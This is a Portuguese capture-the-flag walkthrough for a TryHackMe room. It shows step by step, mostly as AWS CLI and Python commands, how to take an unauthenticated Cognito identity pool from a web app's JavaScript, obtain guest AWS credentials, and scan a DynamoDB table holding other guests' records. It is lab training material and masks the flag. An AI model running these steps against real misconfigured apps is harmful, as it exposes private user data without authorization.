# Dia 3 - Complimentary

Guia da sala [Complimentary](https://tryhackme.com/room/hh-complimentary-05e0b604). O aplicativo de bem-estar fornece credenciais AWS temporárias a visitantes sem login. A função recebida permite ler todos os registros de uma tabela DynamoDB, embora a interface consulte apenas o registro local do navegador. A sala não exige Lab Machine.

## 1. Identificar o mecanismo de acesso

Abra o endereço do aplicativo indicado na sala. Examine o HTML e o `app.js` entregue pelo mesmo site:

```bash
export BASE='http://complimentary-wellness-app-332173347248.s3-website-us-east-1.amazonaws.com'
curl -s "$BASE/app.js"
```

O código usa `AWS.CognitoIdentityCredentials` e revela `IDENTITY_POOL_ID`, região e nome da tabela. A função `guestId()` cria um ID aleatório no `localStorage`, que o navegador usa na chamada `getItem`. Isso limita apenas a consulta feita pelo cliente; a autorização efetiva depende da função IAM entregue pelo Cognito.

## 2. Obter as credenciais de visitante

Na Kali, com AWS CLI, substitua o valor do pool pelo que aparece no `app.js`. Desative o paginador para manter a saída legível:

```bash
export AWS_PAGER=''
export AWS_DEFAULT_REGION=us-east-1
export POOL_ID='COLE_AQUI_O_IDENTITY_POOL_ID'
export IDENTITY_ID=$(aws cognito-identity get-id \
  --identity-pool-id "$POOL_ID" --query IdentityId --output text)
aws cognito-identity get-credentials-for-identity \
  --identity-id "$IDENTITY_ID" > credentials.json
```

O arquivo contém credenciais temporárias. Não o publique nem o adicione ao repositório. Carregue os três campos no ambiente e confirme qual função IAM foi assumida:

```bash
export AWS_ACCESS_KEY_ID=$(python3 -c 'import json;print(json.load(open("credentials.json"))["Credentials"]["AccessKeyId"])')
export AWS_SECRET_ACCESS_KEY=$(python3 -c 'import json;print(json.load(open("credentials.json"))["Credentials"]["SecretKey"])')
export AWS_SESSION_TOKEN=$(python3 -c 'import json;print(json.load(open("credentials.json"))["Credentials"]["SessionToken"])')
aws sts get-caller-identity
```

## 3. Testar o alcance da permissão

Use a tabela identificada no JavaScript. A operação `scan` demonstra que a função de visitante consegue ler registros de outros hóspedes:

```bash
aws dynamodb scan --table-name 'complimentary-GuestWellnessProfiles' \
  --output json > profiles.json
python3 - <<'PY'
import json
data = json.load(open('profiles.json'))
print('Registros acessíveis:', data['Count'])
for item in data['Items']:
    guest = item.get('guest_id', {}).get('S', '')
    notes = item.get('notes', {}).get('S', '')
    if 'THM{' in notes:
        print(guest, notes)
PY
```

Na execução testada, a flag estava no campo `notes` de outro registro. Evite imprimir ou publicar os demais dados dos hóspedes. Envie somente a flag na pergunta da sala e confirme a conclusão.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the flag? | `THM{fr3...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.

[Voltar ao índice Hacker Holidays 2026](README.md)
